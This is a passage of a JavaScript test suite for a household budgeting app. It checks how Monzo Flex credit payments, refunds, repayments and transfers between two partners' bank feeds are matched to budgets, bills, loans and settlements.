  const lidl = grow(G, "transactions").find(r => r.id === "peckish-lidl");
  ok("FLEX Peckish: the Peckish shop is the Flex payment: linked, not added again", lidl.bankId === "f_lidl" && !grow(G, "transactions").some(r => r.id === "bk-monzo-f_lidl"), lidl);
  ok("FLEX Peckish: it takes the bank's amount, and is marked as paid on credit (the Food pot still has the money)", Math.abs(lidl.amount - 39.9) < 0.001 && lidl.creditAccount === "e-flex" && lidl.account === "e-food", lidl);
  ok("FLEX refund: a refund on Flex comes in as a refund on the credit account", tx("f_ebay") && tx("f_ebayref") && Math.abs(tx("f_ebayref").amount + 19.48) < 0.001 && tx("f_ebayref").account === "e-flex");
  ok("REFUND: a card refund of the whole of a payment at the same shop is that payment's refund, same budget, nothing to check", tx("f_ebayref").refundOf === tx("f_ebay").id && tx("f_ebayref").budget === tx("f_ebay").budget && !(tx("f_ebayref").review === true || tx("f_ebayref").review === "TRUE"), [tx("f_ebay"), tx("f_ebayref")]);
  ok("FLEX card check: a £1 check and its release are a payment and its refund, as on the current account", tx("f_chk") && tx("f_chkrel") && Math.abs(tx("f_chk").amount + tx("f_chkrel").amount) < 0.001);
  ok("FLEX declined: a declined Flex payment isn't brought in", !grow(G, "transactions").some(r => r.bankId === "f_dec"));
  ok("FLEX pending: a pending Flex payment comes in, as on the current account", tx("f_rest") && Math.abs(tx("f_rest").amount - 45) < 0.001);
  const rep = grow(G, "moves").filter(r => /rep1/.test(r.id) && !r.deleted);
  ok("FLEX repayment: both sides are one move from the current account to the credit account", rep.length === 1 && rep[0].id === "bk-monzo-m_rep1" && rep[0].from === "e-main" && rep[0].to === "e-flex" && Math.abs(rep[0].amount - 300) < 0.001, rep);
  ok("FLEX repayment: the payment it was brought in as (not checked yet) is taken off: never spending", grow(G, "transactions").find(r => r.id === "bk-monzo-m_rep1").deleted === true && !tx("f_rep1"));
  const today = new Intl.DateTimeFormat("en-CA", {timeZone: "Europe/London"}).format(new RealDate(NOW));
  const val = grow(G, "valuations").find(v => v.id === "bk-" + FLEX + "-" + today);
  ok("FLEX balance: Flex's balance is the credit account's valuation, negative for what's owed", !!val && val.account === "e-flex" && Math.abs(val.amount + 205.37) < 0.001, val);
  // the engine: what's owed, and To do paying it off from each budget's pot
  G.c.CACHE_ = {}; let d = B.load(G.c.allTables_(), today);
  ok("FLEX engine: Budgie shows what's owed on Flex", Math.abs(B.balances(d, today)["e-flex"] + 205.37) < 0.001);
  const td = B.todo(d, "ethan", today), food = td.find(x => x.from === "e-food" && x.to === "e-flex");
  ok("FLEX engine: the Food pot pays off the Lidl shop and the takeaway it didn't pay for (eating out is food)", !!food && Math.abs(food.amount - 84.9) < 0.001 && /credit/.test(food.why), td.map(x => [x.from, x.to, x.amount, x.why]));
  ok("FLEX engine: the repayment isn't spending in any budget", !d.transactions.some(x => Math.abs(x.amount - 300) < 0.001));
  // ----- a pending payment settles at a different amount; a £0 hold goes -----
  monzo.txns = monzo.txns.map(t => t.id === "f_rest" ? Object.assign({}, t, {amount: -4800, settled: iso("2026-11-16", "23:00:00")}) : t).concat([fcard("f_zero", "2026-11-16", -100, "Hotel Check", "holidays", {pending: true})]);
  NOW += 2 * 3600000; G.call({key: G.kE, action: "bank.syncNow"});
  ok("FLEX pending: a pending Flex payment that settles keeps its row, at the settled amount", tx("f_rest") && Math.abs(tx("f_rest").amount - 48) < 0.001 && grow(G, "transactions").filter(r => r.bankId === "f_rest").length === 1);
  ok("FLEX pending: a hold comes in while it's held", !!tx("f_zero"));
  monzo.txns = monzo.txns.map(t => t.id === "f_zero" ? Object.assign({}, t, {amount: 0}) : t);
  NOW += 2 * 3600000; G.call({key: G.kE, action: "bank.syncNow"});
  ok("FLEX zero check: a hold that goes to £0 is taken off", !tx("f_zero") && grow(G, "transactions").some(r => r.bankId === "f_zero"));
  // ----- one side of a repayment read before the other -----
  // the current account's side first (it says it's Flex), then its Flex side
  monzo.txns = monzo.txns.concat([mainFlex("m_rep2", "2026-11-12", -5000, {scheme: "monzo_flex", metadata: {flex_transaction_type: "repayment"}, time: "08:00:00"})]);
  NOW += 2 * 3600000; G.call({key: G.kE, action: "bank.syncNow"});
  const into = (date, amt) => live(G, "moves").filter(m => m.to === "e-flex" && String(m.date).slice(0, 10) === date && Math.abs(m.amount - amt) < 0.001);
  ok("FLEX one side: the current-account side alone is the move", into("2026-11-12", 50).length === 1 && into("2026-11-12", 50)[0].id === "bk-monzo-m_rep2" && !live(G, "transactions").some(r => r.bankId === "m_rep2"), live(G, "moves").filter(m => m.to === "e-flex"));
  monzo.txns = monzo.txns.concat([frepay("f_rep2", "2026-11-12", 5000, {time: "08:00:00"})]);
  NOW += 2 * 3600000; G.call({key: G.kE, action: "bank.syncNow"});
  ok("FLEX one side: its Flex side, read later, is the same move", into("2026-11-12", 50).length === 1, into("2026-11-12", 50));
  // the Flex side first (its current-account side not in the feed yet), then the current account's (which doesn't say it's Flex)
  monzo.txns = monzo.txns.concat([frepay("f_rep3", "2026-11-13", 2500, {time: "10:00:00"})]);
  NOW += 2 * 3600000; G.call({key: G.kE, action: "bank.syncNow"});
  ok("FLEX one side: the Flex side alone is the move, from the current account", into("2026-11-13", 25).length === 1 && into("2026-11-13", 25)[0].from === "e-main", into("2026-11-13", 25));
  monzo.txns = monzo.txns.concat([mainFlex("m_rep3", "2026-11-13", -2500, {time: "10:00:00"})]);
  NOW += 2 * 3600000; G.call({key: G.kE, action: "bank.syncNow"});
  ok("FLEX one side: the current-account side, read later, is the same move and not a payment", into("2026-11-13", 25).length === 1 && !live(G, "transactions").some(r => r.bankId === "m_rep3"), {moves: into("2026-11-13", 25), tx: live(G, "transactions").filter(r => r.bankId === "m_rep3")});
  // paying Flex off in full from the app: both sides come with a merchant ("Flex") and the plan's id, no Flex scheme
  const payoffSide = (id, acc, minor) => mtx(id, "2026-11-14", minor, {account_id: acc, category: "transfers", description: "Flex", merchant: merchant("Flex", "transfers"), metadata: {monzo_flex_id: "monzoflex_examplepayoff"}, time: "11:00:00"});
  monzo.txns = monzo.txns.concat([payoffSide("m_off", "acc_00009main", -7500), payoffSide("f_off", FLEX, 7500)]);
  NOW += 2 * 3600000; G.call({key: G.kE, action: "bank.syncNow"});
  ok("FLEX payoff: paying it off in full (a merchant on both sides) is one move, not spending", into("2026-11-14", 75).length === 1 && into("2026-11-14", 75)[0].from === "e-main" && !live(G, "transactions").some(r => r.bankId === "m_off" || r.bankId === "f_off"), {moves: into("2026-11-14", 75), tx: live(G, "transactions").filter(r => /_off$/.test(r.bankId))});
  // ----- reading again changes nothing -----
  const snap = () => JSON.stringify(["transactions", "moves", "valuations", "exceptions", "settlements"].map(t => grow(G, t).map(r => [r.id, r.deleted, r.amount, r.account, r.budget, r.review, r.creditAccount, r.from, r.to, r.bankId, r.updated])));
  const before = snap();
  NOW += 2 * 3600000; G.call({key: G.kE, action: "bank.syncNow"});
  NOW += 2 * 3600000; G.call({key: G.kE, action: "bank.syncNow"});
  ok("FLEX re-read: reading the same again changes nothing", snap() === before);
  // the other way round: the bank brings the Flex shop in first, then Peckish posts it against the Food pot
  monzo.txns = monzo.txns.concat([fcard("f_tesco", "2026-11-16", -2215, "Tesco", "groceries")]);
  NOW += 2 * 3600000; G.call({key: G.kE, action: "bank.syncNow"});
  ok("FLEX Peckish later: the bank's copy comes in first, on the credit account", !!tx("f_tesco") && tx("f_tesco").id === "bk-monzo-f_tesco" && tx("f_tesco").account === "e-flex");
  G.call({key: G.kE, ops: [{op: "put", table: "transactions", row: {id: "peckish-tesco", date: "2026-11-16", person: "ethan", amount: 21, budget: "e-food-b", account: "e-food", note: "Tesco shop (Peckish)", source: "peckish"}}]});
  NOW += 2 * 3600000; G.call({key: G.kE, action: "bank.syncNow"});
  const tes = grow(G, "transactions").find(r => r.id === "peckish-tesco");
  ok("FLEX Peckish later: the Peckish shop posted after is linked, marked as paid on credit, and the bank's copy goes", tes.bankId === "f_tesco" && Math.abs(tes.amount - 22.15) < 0.001 && tes.creditAccount === "e-flex" && grow(G, "transactions").find(r => r.id === "bk-monzo-f_tesco").deleted === true, tes);
  monzo.accounts = keepAcc; delete monzo.flexBalance;
}
{
  // A Flex statement planned as a bill (from a Flex pot, paying off the credit account): the repayment pays it
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z");
  const keepAcc = monzo.accounts; monzo.accounts = keepAcc.concat([flexAcc]);
  monzo.flexBalance = {id: FLEX, body: {balance: -1000, total_balance: -1000, currency: "GBP"}};
  monzo.txns = monzoData(planned).concat([mainFlex("m_stmt", "2026-11-12", -4500, {scheme: "monzo_flex", time: "07:00:00"}), frepay("f_stmt", "2026-11-12", 4500, {time: "07:00:00"})]);
  const G = flexEnv(t => {
    t.accounts.push({id: "e-flexpot", owner: "ethan", name: "Flex pot", kind: "pot", order: 6});
    t.bills.push({id: "e-flexstmt", person: "ethan", name: "Flex statement", amount: 40, account: "e-flexpot", creditAccount: "e-flex", variable: true, unit: "month", on: "12", start: "2026-11-01"});
    t.settings.push({person: "ethan", key: "bank.map." + FLEX, value: "e-flex"});
  });
  connectMonzo(G, {pot_bills: "e-bills", pot_food: "e-food"});
  const ex = grow(G, "exceptions").filter(x => x.item === "e-flexstmt" && !x.deleted);
  ok("FLEX statement: the repayment pays the planned statement (marked paid, at the bank's amount)", ex.some(x => x.action === "paid" && x.bankId === "m_stmt") && ex.some(x => x.action === "amount" && Math.abs(x.amount - 45) < 0.001), ex);
  ok("FLEX statement: and isn't a move or a payment as well", !live(G, "moves").some(m => /_stmt/.test(m.id)) && !live(G, "transactions").some(r => /_stmt/.test(String(r.bankId))));
  const snap = () => JSON.stringify(["moves", "exceptions", "transactions"].map(t => grow(G, t).map(r => [r.id, r.deleted, r.amount, r.updated])));
  const before = snap(); NOW += 2 * 3600000; G.call({key: G.kE, action: "bank.syncNow"});
  ok("FLEX statement: reading again changes nothing", snap() === before);
  monzo.accounts = keepAcc; delete monzo.flexBalance;
}

// ================= money between the two of you that wasn't planned: one settlement (1.7.3) =================
// (each side read straight from the shapes the two feeds make; every name and amount is made up)
{
  NOW = RealDate.parse("2026-11-17T12:00:00Z");
  const readE = (G, txns) => G.c.bankApply_("ethan", {provider: "monzo", accounts: [], txns: txns.map(t => Object.assign({acc: "acc_00009main", pending: false, declined: false, card: false, pot: "", load: false, category: "transfers"}, t))}, "2026-10-01", []);
  const readS = (G, txns) => G.c.bankApply_("sophie", {provider: "starling", accounts: [], txns: txns.map(t => Object.assign({acc: "sacc-0001", pending: false, declined: false, reversed: false, card: false, pot: "", load: false, category: "general"}, t))}, "2026-10-01", []);
  const sets = G => grow(G, "settlements").filter(r => !r.deleted && r.deleted !== "TRUE");
  const liveTx = G => grow(G, "transactions").filter(r => !r.deleted && r.deleted !== "TRUE");
  const eIn = {id: "tx_air", date: "2026-11-08", amount: -23.5, name: "SOPHIE EXAMPLE"}, sOut = {id: "sfi-air", date: "2026-11-08", amount: 23.5, name: "Ethan Example"};
  const tags = r => String(r.bankId || "").split(",").sort().join(",");
  const snap = G => JSON.stringify(["transactions", "settlements", "exceptions", "moves"].map(t => grow(G, t).map(r => [r.id, r.deleted, r.amount, r.bankId, r.updated])));
  // her side first, then his
  let G = bankEnv();
  readS(G, [sOut]);
  let s1 = sets(G);
  ok("SET: a payment to your partner that wasn't planned is one settlement, from you to them", s1.length === 1 && s1[0].from === "sophie" && s1[0].to === "ethan" && Math.abs(s1[0].amount - 23.5) < 0.001 && String(s1[0].date).slice(0, 10) === "2026-11-08" && s1[0].bankId === "sophie:sfi-air", s1);
  ok("SET: and never a spending row", !liveTx(G).some(r => r.bankId === "sfi-air"));
  readE(G, [eIn]);
  s1 = sets(G);
  ok("SET: the other side's read finds the same one and reuses it (one settlement, both payments on it)", s1.length === 1 && tags(s1[0]) === "ethan:tx_air,sophie:sfi-air", s1);
  ok("SET: money in from your partner isn't a payment either", !liveTx(G).some(r => r.bankId === "tx_air"));
  let before = snap(G); readS(G, [sOut]); readE(G, [eIn]); readE(G, [eIn]);
  ok("SET: reading either side again changes nothing", snap(G) === before);
  {
    // LATE: the planned bills share paid ten days late is that share (ticked off), not settling up, from either side
    const GL = bankEnv(), sLate = {id: "sfi-late", date: "2026-11-11", amount: 140, name: "Ethan Example"}, eLate = {id: "tx_late", date: "2026-11-11", amount: -140, name: "SOPHIE EXAMPLE"};
    readS(GL, [sLate]); readE(GL, [eLate]);
    ok("LATE: a late planned share isn't settling up", sets(GL).length === 0, sets(GL));
    ok("LATE: nor a spending row on either side", !liveTx(GL).some(r => /late/.test(String(r.bankId || r.id))), liveTx(GL));
    ok("LATE: it ticks off the planned share", grow(GL, "exceptions").some(r => r.item === "s-to-e-bills" && r.date === "2026-11-01" && /paid/.test(r.action) && !r.deleted), grow(GL, "exceptions"));
  }
  // how it shows: Between you two, the same from both sides
  G.c.CACHE_ = {}; let d = B.load(G.c.allTables_(), "2026-11-17");
  const bE = B.between(d, "ethan", "2026-11-17"), bS = B.between(d, "sophie", "2026-11-17");
  ok("SET engine: Between you two counts it once, and both of you see the same", Math.abs(bE.net + 23.5) < 0.001 && Math.abs(bS.net - 23.5) < 0.001, {ethan: bE.net, sophie: bS.net});
  ok("SET engine: the money leaves her account once and arrives in his once", B.flows(d, "2026-11-07", "2026-11-08").filter(f => f.src === s1[0].id).map(f => f.account + " " + f.amount).sort().join("|") === "e-main 23.5|s-main -23.5");
  // with the half of the cash purchase he logged as split, they're square
  G.call({key: G.kE, ops: [{op: "put", table: "transactions", row: {id: "app-airfryer", date: "2026-11-07", person: "ethan", amount: 47, budget: "e-fun", account: "e-main", split: "half", note: "Second-hand air fryer (cash)", source: "app"}}]});
  G.c.CACHE_ = {}; d = B.load(G.c.allTables_(), "2026-11-17");
  ok("SET engine: with the shared purchase logged, her paying her half leaves you square", Math.abs(B.between(d, "ethan", "2026-11-17").net) < 0.001 && Math.abs(B.between(d, "sophie", "2026-11-17").net) < 0.001);
  // his side first (only he is connected so far), then hers
  G = bankEnv(); readE(G, [eIn]);
  s1 = sets(G);
  ok("SET one side: his read alone makes the settlement, from her to him", s1.length === 1 && s1[0].id === "bk-monzo-tx_air" && s1[0].from === "sophie" && s1[0].to === "ethan" && s1[0].bankId === "ethan:tx_air", s1);
  readS(G, [sOut]); s1 = sets(G);
  ok("SET one side: her read later reuses it", s1.length === 1 && tags(s1[0]) === "ethan:tx_air,sophie:sfi-air" && !liveTx(G).some(r => r.bankId === "sfi-air"), s1);
  // a day apart in the two banks, and two the same on one day
  G = bankEnv(); readS(G, [sOut, Object.assign({}, sOut, {id: "sfi-air2"})]); readE(G, [Object.assign({}, eIn, {date: "2026-11-09"}), Object.assign({}, eIn, {id: "tx_air2", date: "2026-11-09"})]);
  s1 = sets(G);
  ok("SET: two the same, a day apart in the two banks, are two settlements, each with one payment from each side", s1.length === 2 && s1.every(r => /^ethan:tx_air2?,sophie:sfi-air2?$/.test(tags(r))), s1.map(tags));
  // logged on a phone first ("I've paid")
  G = bankEnv();
  G.call({key: G.kS, ops: [{op: "put", table: "settlements", row: {id: "set-phone", date: "2026-11-08", from: "sophie", to: "ethan", amount: 23.5, key: "split:2026-11-08", note: "Settled up"}}]});
  readS(G, [sOut]); readE(G, [eIn]); s1 = sets(G);
  ok("SET: one logged on a phone is reused from both sides, not added again", s1.length === 1 && s1[0].id === "set-phone" && tags(s1[0]) === "ethan:tx_air,sophie:sfi-air" && s1[0].key === "split:2026-11-08", s1);
  // a regular payment between you keeps its own matching
  G = bankEnv();
  readE(G, [{id: "tx_billshare", date: "2026-11-01", amount: -140, name: "SOPHIE EXAMPLE"}]);
  readS(G, [{id: "sfi-billshare", date: "2026-11-01", amount: 140, name: "Ethan Example"}]);
  ok("SET planned: the planned bills share is still the planned transfer, from both sides (no settlement, no payment)", sets(G).length === 0 && !liveTx(G).length && grow(G, "exceptions").some(x => x.item === "s-to-e-bills" && x.action === "paid" && x.bankId === "sfi-billshare"), {sets: sets(G), tx: liveTx(G)});
  // one a few days from a regular payment between you, for a different amount, isn't taken for settling up as well
  G = bankEnv();
  readS(G, [{id: "sfi-billshare2", date: "2026-11-02", amount: 145, name: "Ethan Example"}]); readE(G, [{id: "tx_billshare2", date: "2026-11-02", amount: -145, name: "SOPHIE EXAMPLE"}]);
  ok("SET planned: £145 the day after a planned £140 bills share isn't a settlement too (it's left to check, as before)", sets(G).length === 0 && liveTx(G).some(r => r.bankId === "sfi-billshare2"), {sets: sets(G), tx: liveTx(G)});
  // but one already logged on a phone for exactly that amount is that one (a loan repayment ticked in To do, say)
  G = bankEnv();
  G.call({key: G.kS, ops: [{op: "put", table: "settlements", row: {id: "set-145", date: "2026-11-02", from: "sophie", to: "ethan", amount: 145, key: "", note: "Paid back"}}]});
  readS(G, [{id: "sfi-145", date: "2026-11-02", amount: 145, name: "Ethan Example"}]);
  ok("SET logged: £145 logged on a phone is matched to her bank's £145, even near a planned £140 share", sets(G).length === 1 && sets(G)[0].id === "set-145" && tags(sets(G)[0]) === "sophie:sfi-145" && !liveTx(G).some(r => r.bankId === "sfi-145"), {sets: sets(G), tx: liveTx(G)});
  // a payment that doesn't name your partner isn't taken for one between you
  G = bankEnv(); readS(G, [{id: "sfi-other", date: "2026-11-08", amount: 23.5, name: "E Smith"}]);
  ok("SET names: a payment that doesn't name your partner stays a payment", sets(G).length === 0 && liveTx(G).some(r => r.bankId === "sfi-other"));
  // a hold waits; a reversed one is taken off, and comes back if the bank shows it again
  G = bankEnv(); readS(G, [Object.assign({}, sOut, {pending: true})]);
  ok("SET pending: a pending payment between you waits until it's settled", sets(G).length === 0 && !liveTx(G).length);
  readS(G, [sOut]); ok("SET pending: then it's the settlement", sets(G).length === 1);
  readS(G, [Object.assign({}, sOut, {reversed: true})]);
  ok("SET reversed: a reversed one is taken off", sets(G).length === 0);
  readS(G, [sOut]); ok("SET reversed: and comes back if the bank shows it again", sets(G).length === 1 && sets(G)[0].bankId === "sophie:sfi-air");
  // one reversed on one side only: still the other side's
  readE(G, [eIn]); readS(G, [Object.assign({}, sOut, {reversed: true})]);
  ok("SET reversed: reversed on her side only, it stays as his", sets(G).length === 1 && sets(G)[0].bankId === "ethan:tx_air", sets(G));
  // a loan repayment between you is that repayment
  NOW = RealDate.parse("2026-12-30T12:00:00Z");
  G = bankEnv(); readS(G, [{id: "sfi-sofa", date: "2026-12-28", amount: 200, name: "Ethan Example"}]); readE(G, [{id: "tx_sofa", date: "2026-12-28", amount: -200, name: "SOPHIE EXAMPLE"}]);
  s1 = sets(G);
  ok("SET loan: a repayment due on a loan between you is that repayment, once", s1.length === 1 && s1[0].loan === "sofa" && s1[0].key === "loan:sofa:2026-12-28" && tags(s1[0]) === "ethan:tx_sofa,sophie:sfi-sofa", s1);
  G.c.CACHE_ = {}; d = B.load(G.c.allTables_(), "2026-12-30");
  // the rent and bills shares paid together in one payment: both shares, never an IOU paid ahead or settling up
  NOW = RealDate.parse("2026-12-16T12:00:00Z");
  let G9 = bankEnv(); readE(G9, [{id: "tx_both", date: "2026-12-15", amount: -640, name: "SOPHIE EXAMPLE"}]);
  G9.c.CACHE_ = {}; let d9 = B.load(G9.c.allTables_(), "2026-12-16");
  const paidOn = (id, a, z) => B.occurrences(d9, d9.byId[id], a, z).filter(o => o.paid).map(o => o.orig);
  ok("SET shares: the rent and bills shares paid together are both those shares, not an IOU or settling up", sets(G9).length === 0 && paidOn("s-to-e-rent", "2026-12-01", "2026-12-31").length === 1 && paidOn("s-to-e-bills", "2026-12-01", "2026-12-31").length === 1 && B.loans(d9, "ethan", "2026-12-16")[0].paid === 0, {sets: sets(G9), ex: grow(G9, "exceptions").filter(x => /bankpaid/.test(x.id)).map(x => [x.item, x.date])});
  readE(G9, [{id: "tx_both", date: "2026-12-15", amount: -640, name: "SOPHIE EXAMPLE"}]);
  ok("SET shares: reading it again adds nothing", sets(G9).length === 0 && grow(G9, "exceptions").filter(x => /bankpaid/.test(x.id) && !x.deleted).length === 2);
  NOW = RealDate.parse("2026-12-30T12:00:00Z");
  ok("SET loan: it pays December's repayment and isn't settling up as well", B.loans(d, "ethan", "2026-12-30")[0].paid === 200 && Math.abs(B.between(d, "ethan", "2026-12-30").net - B.between(B.load(fixture(), "2026-12-30"), "ethan", "2026-12-30").net) < 0.001);
  NOW = RealDate.parse("2026-11-17T12:00:00Z");
  // a payment the bank brought in before this release
  G = bankEnv(t => {
    t.transactions.push({id: "bk-starling-sfi-old", date: "2026-11-08", person: "sophie", amount: 23.5, budget: "", account: "s-main", note: "Ethan Example", source: "starling", bankId: "sfi-old", review: true, by: "bank"});
    t.transactions.push({id: "bk-starling-sfi-gift", date: "2026-11-09", person: "sophie", amount: 15, budget: "s-fun", account: "s-main", note: "Ethan Example", source: "starling", bankId: "sfi-gift", review: false, by: "bank"});
  });
  const sophieBefore = JSON.stringify(grow(G, "transactions").filter(r => r.person === "sophie"));
  readE(G, [Object.assign({}, eIn, {id: "tx_old"})]);
  ok("SET privacy: his read never changes her rows", JSON.stringify(grow(G, "transactions").filter(r => r.person === "sophie")) === sophieBefore);
  readS(G, [Object.assign({}, sOut, {id: "sfi-old"}), {id: "sfi-gift", date: "2026-11-09", amount: 15, name: "Ethan Example"}]);
  const old = grow(G, "transactions").find(r => r.id === "bk-starling-sfi-old"), gift = grow(G, "transactions").find(r => r.id === "bk-starling-sfi-gift");
  ok("SET migration: her earlier payment to him with nothing said about it becomes the (same) settlement", old.deleted === true && sets(G).length === 1 && tags(sets(G)[0]) === "ethan:tx_old,sophie:sfi-old", {old, sets: sets(G)});
  ok("SET migration: one she'd given a budget stays her payment", gift.deleted !== true && gift.budget === "s-fun" && !sets(G).some(r => /gift/.test(r.bankId)));
  before = snap(G); readS(G, [Object.assign({}, sOut, {id: "sfi-old"}), {id: "sfi-gift", date: "2026-11-09", amount: 15, name: "Ethan Example"}]);
  ok("SET migration: reading again changes nothing", snap(G) === before);
  // a phone can't rewrite what the bank recorded
  G = bankEnv(); readE(G, [eIn]);
  const r = G.call({key: G.kS, ops: [{op: "put", table: "settlements", row: {id: "bk-monzo-tx_air", amount: 2.35, bankId: "sophie:made-up"}}]});
  const after = grow(G, "settlements").find(x => x.id === "bk-monzo-tx_air");
  ok("SET: a phone can't change the amount or the bank payments of one the bank recorded", Math.abs(after.amount - 23.5) < 0.001 && after.bankId === "ethan:tx_air", {r: r.rejected, after});
}
// ================= round 2 sweep 2: payments between you that are exactly something planned =================
// (every name and amount is made up)
{
  const readE = (G, txns) => G.c.bankApply_("ethan", {provider: "monzo", accounts: [], txns: txns.map(t => Object.assign({acc: "acc_00009main", pending: false, declined: false, card: false, pot: "", load: false, category: "transfers"}, t))}, "2026-10-01", []);
  const readS = (G, txns) => G.c.bankApply_("sophie", {provider: "starling", accounts: [], txns: txns.map(t => Object.assign({acc: "sacc-0001", pending: false, declined: false, reversed: false, card: false, pot: "", load: false, category: "general"}, t))}, "2026-10-01", []);
  const live = r => !r.deleted && r.deleted !== "TRUE";
  const sets = G => grow(G, "settlements").filter(live), liveTx = G => grow(G, "transactions").filter(live).filter(r => r.bankId);
  const paidX = G => grow(G, "exceptions").filter(x => /bankpaid/.test(x.id) && live(x)).map(x => x.item + "@" + x.date).sort();
  // EXACT1: an IOU of £110 a month due on the 13th, paid with the £500 rent share in one £610 payment. £610 is within a
  // quarter of the £500 share, which used to make it a payment for her to check (and nothing at all on his side)
  NOW = RealDate.parse("2026-12-14T12:00:00Z");
  let G = bankEnv(t => { t.loans[0].amount = 1200; t.loans[0].repay = 110; t.loans[0].repayDay = "13"; t.loans[0].repayFrom = "2026-12-13"; });
  readS(G, [{id: "sfi-both", date: "2026-12-13", amount: 610, name: "Ethan Example"}]);
  ok("EXACT1: an IOU repayment and the rent share in one payment are both, even when it's close to the rent share alone", sets(G).length === 1 && sets(G)[0].loan === "sofa" && Math.abs(sets(G)[0].amount - 110) < 0.001 && sets(G)[0].key === "loan:sofa:2026-12-13" && JSON.stringify(paidX(G)) === JSON.stringify(["s-to-e-rent@2026-12-13"]) && !liveTx(G).length, {sets: sets(G), paid: paidX(G), tx: liveTx(G)});
  // EXACT2: the IOU repayment alone (£120 on 28 November), three days before a £130 bills share
  NOW = RealDate.parse("2026-11-30T12:00:00Z");
  G = bankEnv(t => { t.loans[0].repay = 120; t.loans[0].repayFrom = "2026-11-28"; t.transfers[1].amount = 130; });
  readS(G, [{id: "sfi-iou", date: "2026-11-28", amount: 120, name: "Ethan Example"}]); readE(G, [{id: "tx_iou", date: "2026-11-28", amount: -120, name: "SOPHIE EXAMPLE"}]);
  ok("EXACT2: an IOU repayment to the penny is that repayment, from both sides, though a bills share near its amount is due in 3 days", sets(G).length === 1 && sets(G)[0].key === "loan:sofa:2026-11-28" && String(sets(G)[0].bankId).split(",").sort().join(",") === "ethan:tx_iou,sophie:sfi-iou" && !liveTx(G).length, {sets: sets(G), tx: liveTx(G)});
  // EXACT3: the rent share and a £110 bills share on the same day, paid together
  NOW = RealDate.parse("2026-12-14T12:00:00Z");
  G = bankEnv(t => { t.transfers[1].amount = 110; t.transfers[1].on = "13"; });
  readS(G, [{id: "sfi-two", date: "2026-12-13", amount: 610, name: "Ethan Example"}]);
  ok("EXACT3: two regular payments paid together are both, when the smaller is under a quarter of the larger", !sets(G).length && !liveTx(G).length && JSON.stringify(paidX(G)) === JSON.stringify(["s-to-e-bills@2026-12-13", "s-to-e-rent@2026-12-13"]), {sets: sets(G), paid: paidX(G), tx: liveTx(G)});
  // EXACT4: the last IOU repayment with the rent share: more than all that's still owed on the IOU, so it was taken
  // for £700 of plain settling up (the IOU still owed, the rent share unpaid, and Ethan owing her £700)
  NOW = RealDate.parse("2027-02-14T12:00:00Z");
  G = bankEnv(t => { t.loans[0].repayDay = "13"; t.loans[0].repayFrom = "2026-12-13"; t.settlements.push({id: "p1", date: "2026-12-13", from: "sophie", to: "ethan", amount: 200, loan: "sofa", key: "loan:sofa:2026-12-13"}, {id: "p2", date: "2027-01-13", from: "sophie", to: "ethan", amount: 200, loan: "sofa", key: "loan:sofa:2027-01-13"}); });
  readS(G, [{id: "sfi-last", date: "2027-02-13", amount: 700, name: "Ethan Example"}]);
  const last = sets(G).find(r => /sfi-last/.test(r.bankId));
  G.c.CACHE_ = {}; let d = B.load(G.c.allTables_(), "2027-02-14");
  ok("EXACT4: the last IOU repayment and the rent share together are both: the IOU is paid off and nothing else is owed", last && last.loan === "sofa" && Math.abs(last.amount - 200) < 0.001 && JSON.stringify(paidX(G)) === JSON.stringify(["s-to-e-rent@2027-02-13"]) && B.loans(d, "ethan", "2027-02-14")[0].left === 0 && Math.abs(B.between(d, "ethan", "2027-02-14").net) < 0.001, {sets: sets(G), paid: paidX(G), between: B.between(d, "ethan", "2027-02-14").net});
  // and £145 the day after a planned £140 share is still left for her to check (nothing planned explains it)
  NOW = RealDate.parse("2026-11-17T12:00:00Z");
  G = bankEnv(); readS(G, [{id: "sfi-145", date: "2026-11-02", amount: 145, name: "Ethan Example"}]);
  ok("EXACT: an amount nothing planned explains, close to a planned share, is still left to check", !sets(G).length && liveTx(G).some(r => r.bankId === "sfi-145"));
}
// ================= round 2 sweep 2: both banks read the same payment of two regular payments together =================
{
  const readE = (G, txns) => G.c.bankApply_("ethan", {provider: "monzo", accounts: [], txns: txns.map(t => Object.assign({acc: "acc_00009main", pending: false, declined: false, card: false, pot: "", load: false, category: "transfers"}, t))}, "2026-10-01", []);
  const readS = (G, txns) => G.c.bankApply_("sophie", {provider: "starling", accounts: [], txns: txns.map(t => Object.assign({acc: "sacc-0001", pending: false, declined: false, reversed: false, card: false, pot: "", load: false, category: "general"}, t))}, "2026-10-01", []);
  const live = r => !r.deleted && r.deleted !== "TRUE";
  const sets = G => grow(G, "settlements").filter(live), liveTx = G => grow(G, "transactions").filter(live).filter(r => r.bankId);
  const snap = G => JSON.stringify(["transactions", "settlements", "exceptions", "moves"].map(t => grow(G, t).map(r => [r.id, r.deleted, r.amount, r.bankId, r.updated])));
  const sIn = {id: "sfi-both", date: "2026-12-15", amount: 640, name: "Ethan Example"}, eIn = {id: "tx_both", date: "2026-12-15", amount: -640, name: "SOPHIE EXAMPLE"};
  NOW = RealDate.parse("2026-12-16T12:00:00Z");
  [["her side first", (G) => { readS(G, [sIn]); readE(G, [eIn]); }], ["his side first", (G) => { readE(G, [eIn]); readS(G, [sIn]); }]].forEach(([how, run]) => {
    const G = bankEnv(); run(G);
    G.c.CACHE_ = {}; const d = B.load(G.c.allTables_(), "2026-12-16");
    const paid = id => B.occurrences(d, d.byId[id], "2026-12-01", "2026-12-31").filter(o => o.paid).length;
    ok("BOTH (" + how + "): the rent and bills shares in one payment are both shares, and the second bank's read isn't settling up as well", !sets(G).length && !liveTx(G).length && paid("s-to-e-rent") === 1 && paid("s-to-e-bills") === 1 && Math.abs(B.between(d, "ethan", "2026-12-16").net) < 0.001, {sets: sets(G), between: B.between(d, "ethan", "2026-12-16").net});
    const before = snap(G); readS(G, [sIn]); readE(G, [eIn]);
    ok("BOTH (" + how + "): reading either side again changes nothing", snap(G) === before);
  });
  // an IOU repayment and the rent share in one go, read by her bank and then his (close to the rent share alone)
  NOW = RealDate.parse("2026-12-14T12:00:00Z");
  const G = bankEnv(t => { t.loans[0].amount = 1200; t.loans[0].repay = 110; t.loans[0].repayDay = "13"; t.loans[0].repayFrom = "2026-12-13"; });
  readS(G, [{id: "sfi-both", date: "2026-12-13", amount: 610, name: "Ethan Example"}]); readE(G, [{id: "tx_both", date: "2026-12-13", amount: -610, name: "SOPHIE EXAMPLE"}]);
  ok("BOTH: his bank's read of an IOU repayment and the rent share finds her settlement for it", sets(G).length === 1 && String(sets(G)[0].bankId).split(",").sort().join(",") === "ethan:tx_both,sophie:sfi-both" && !liveTx(G).length, sets(G));
